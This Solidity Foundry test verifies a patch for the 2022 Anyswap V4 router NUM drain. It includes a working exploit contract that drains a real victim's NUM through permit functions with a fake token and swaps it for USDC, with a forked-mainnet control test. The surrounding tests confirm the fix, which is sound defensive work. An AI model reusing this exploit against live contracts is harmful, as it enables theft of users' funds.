// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Multichain / Anyswap V4 router NUM drain (Nov 2022).
//
// The fix (patch/fix.diff): the three `*WithPermit` swap-out functions of
// AnyswapV4Router require `from == msg.sender`, so the router only ever pulls the
// caller's own underlying (the invariant of Multichain's later AnyswapV6Router,
// which removed these entry points). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/AnyswapV4Router.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-11-NUM_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IRouter {
    function anySwapOutUnderlyingWithPermit(
        address from,
        address token,
        address to,
        uint256 amount,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForTokensUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForNativeUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;
}

interface IUniRouterV3Like {
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to)
        external
        payable
        returns (uint256 amountOut);
}

address constant ROUTER_ADDR = 0x765277EebeCA2e31912C9946eAe1021199B39C61;
address constant NUM_ADDR = 0x3496B523e5C00a4b4150D6721320CdDb234c3079;
address constant USDC_ADDR = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant UNI_ROUTER_ADDR = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
address constant VICTIM = 0x78AC2624a2Cd193E8dEfE9F39A9528e8bd4a368c;
uint256 constant AMOUNT = 557_754_450_001_980_916_242_788; // the victim's full NUM balance

/// The attack of test/NUM_exp.sol, as the Playground runs it
/// (scripts/poc-configs/synthetic/NumDrain.sol): this contract is the fake `token`.
contract NumDrain {
    address public immutable receiver;

    constructor(address _receiver) {
        receiver = _receiver;
    }

    function run() external {
        IRouter(ROUTER_ADDR).anySwapOutUnderlyingWithPermit(
            VICTIM,
            address(this),
            address(this),
            AMOUNT,
            100_000_000_000_000_000_000,
            0,
            bytes32(uint256(0x3078)),
            bytes32(uint256(0x3078)),
            12
        );
        IERC20Like(NUM_ADDR).approve(UNI_ROUTER_ADDR, type(uint256).max);
        IERC20Like(WETH_ADDR).approve(UNI_ROUTER_ADDR, type(uint256).max);
        IERC20Like(NUM_ADDR).transfer(UNI_ROUTER_ADDR, AMOUNT);
        address[] memory path = new address[](2);
        path[0] = NUM_ADDR;
        path[1] = USDC_ADDR;
        IUniRouterV3Like(UNI_ROUTER_ADDR).swapExactTokensForTokens(0, 0, path, receiver);
    }

    function underlying() external pure returns (address) {
        return NUM_ADDR;
    }

    function depositVault(uint256, address) external pure returns (uint256) {
        return AMOUNT;
    }

    function burn(address, uint256) external pure returns (bool) {
        return true;
    }
}

/// Minimal honest anyToken (AnyswapV1ERC20 shape) for the functionality tests:
/// depositVault mints against underlying already received, burn is router-only.
contract HonestAnyToken {
    address public immutable underlying;
    address public immutable router;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    constructor(address _underlying, address _router) {
        underlying = _underlying;
        router = _router;
    }

    function depositVault(uint256 amount, address to) external returns (uint256) {
        require(msg.sender == router, "only router");
        require(IERC20Like(underlying).balanceOf(address(this)) >= totalSupply + amount, "not backed");
        balanceOf[to] += amount;
        totalSupply += amount;
        return amount;
    }

    function burn(address from, uint256 amount) external returns (bool) {
        require(msg.sender == router, "only router");
        balanceOf[from] -= amount;
        totalSupply -= amount;
        return true;
    }
}

contract NUMPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x765277eebeca2e31912c9946eae1021199b39c61.hex";
    address constant ATTACKER = 0x00000000000000000000000000000000DeaDBeef;
    IRouter constant ROUTER = IRouter(ROUTER_ADDR);
    IERC20Like constant NUM = IERC20Like(NUM_ADDR);
    IERC20Like constant USDC = IERC20Like(USDC_ADDR);

    event LogAnySwapOut(
        address indexed token, address indexed from, address indexed to, uint256 amount, uint256 fromChainID, uint256 toChainID
    );

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_029_969);
        vm.label(ROUTER_ADDR, "AnyswapV4Router");
        vm.label(NUM_ADDR, "NUM");
        vm.label(USDC_ADDR, "USDC");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployDrain() internal returns (NumDrain) {
        // CREATE2 with a fixed salt: avoids any collision with code already in the fork state.
        return new NumDrain{salt: bytes32(uint256(0x4e554d))}(ATTACKER);
    }

    /// Control: on the original router the attack takes the victim's NUM and dumps it for USDC.
    function test_vulnerable_drainsVictimNum() public {
        assertEq(NUM.balanceOf(VICTIM), AMOUNT, "victim holds the drained amount");
        assertGe(NUM.allowance(VICTIM, ROUTER_ADDR), AMOUNT, "standing approval to the router");
        uint256 usdcBefore = USDC.balanceOf(ATTACKER);

        NumDrain drain = _deployDrain();
        drain.run();

        emit log_named_decimal_uint("vulnerable: victim NUM after", NUM.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", USDC.balanceOf(ATTACKER) - usdcBefore, 6);
        assertEq(NUM.balanceOf(VICTIM), 0, "victim drained");
        assertGt(USDC.balanceOf(ATTACKER) - usdcBefore, 13_000e6, "attacker cashed out the NUM");
    }

    /// The patched router: the same attack reverts and the victim keeps its NUM.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = NUM.balanceOf(VICTIM);
        uint256 usdcBefore = USDC.balanceOf(ATTACKER);

        NumDrain drain = _deployDrain();
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        drain.run();

        emit log_named_decimal_uint("patched: victim NUM after", NUM.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker USDC after", USDC.balanceOf(ATTACKER), 6);
        assertEq(victimBefore, AMOUNT);
        assertEq(NUM.balanceOf(VICTIM), victimBefore, "victim keeps its NUM");
        assertEq(USDC.balanceOf(ATTACKER), usdcBefore, "attacker gets no USDC");
        assertEq(NUM.balanceOf(address(drain)), 0, "nothing reached the fake token");
    }

    /// The two path-based permit variants share the bug and are guarded the same way,
    /// even with an honest anyToken as path[0].
    function test_patched_pathPermitVariantsRejectThirdParty() public {
        _applyPatch();
        HonestAnyToken anyNum = new HonestAnyToken(NUM_ADDR, ROUTER_ADDR);
        address[] memory path = new address[](2);
        path[0] = address(anyNum);
        path[1] = WETH_ADDR;

        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForTokensUnderlyingWithPermit(
            VICTIM, AMOUNT, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 12
        );
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForNativeUnderlyingWithPermit(
            VICTIM, AMOUNT, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 12
        );
        assertEq(NUM.balanceOf(VICTIM), AMOUNT, "victim keeps its NUM");
    }

    /// Honest use still works: the owner swaps out its own NUM through the permit
    /// entry point (from == msg.sender). The NUM moves into the anyToken, anyTokens are
    /// minted to and burned from the owner, and LogAnySwapOut is emitted for the bridge.
    function test_patched_ownerSwapOutWithPermitStillWorks() public {
        _applyPatch();
        HonestAnyToken anyNum = new HonestAnyToken(NUM_ADDR, ROUTER_ADDR);
        uint256 amount = 1000 ether;
        address remoteRecipient = makeAddr("remoteRecipient");

        vm.expectEmit(true, true, true, true, ROUTER_ADDR);
        emit LogAnySwapOut(address(anyNum), VICTIM, remoteRecipient, amount, block.chainid, 12);
        vm.prank(VICTIM);
        ROUTER.anySwapOutUnderlyingWithPermit(
            VICTIM, address(anyNum), remoteRecipient, amount, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 12
        );

        assertEq(NUM.balanceOf(VICTIM), AMOUNT - amount, "owner paid its own NUM");
        assertEq(NUM.balanceOf(address(anyNum)), amount, "anyToken holds the underlying");
        assertEq(anyNum.balanceOf(VICTIM), 0, "minted anyTokens were burned");
        assertEq(anyNum.totalSupply(), 0, "burned for the cross-chain mint");
    }
}
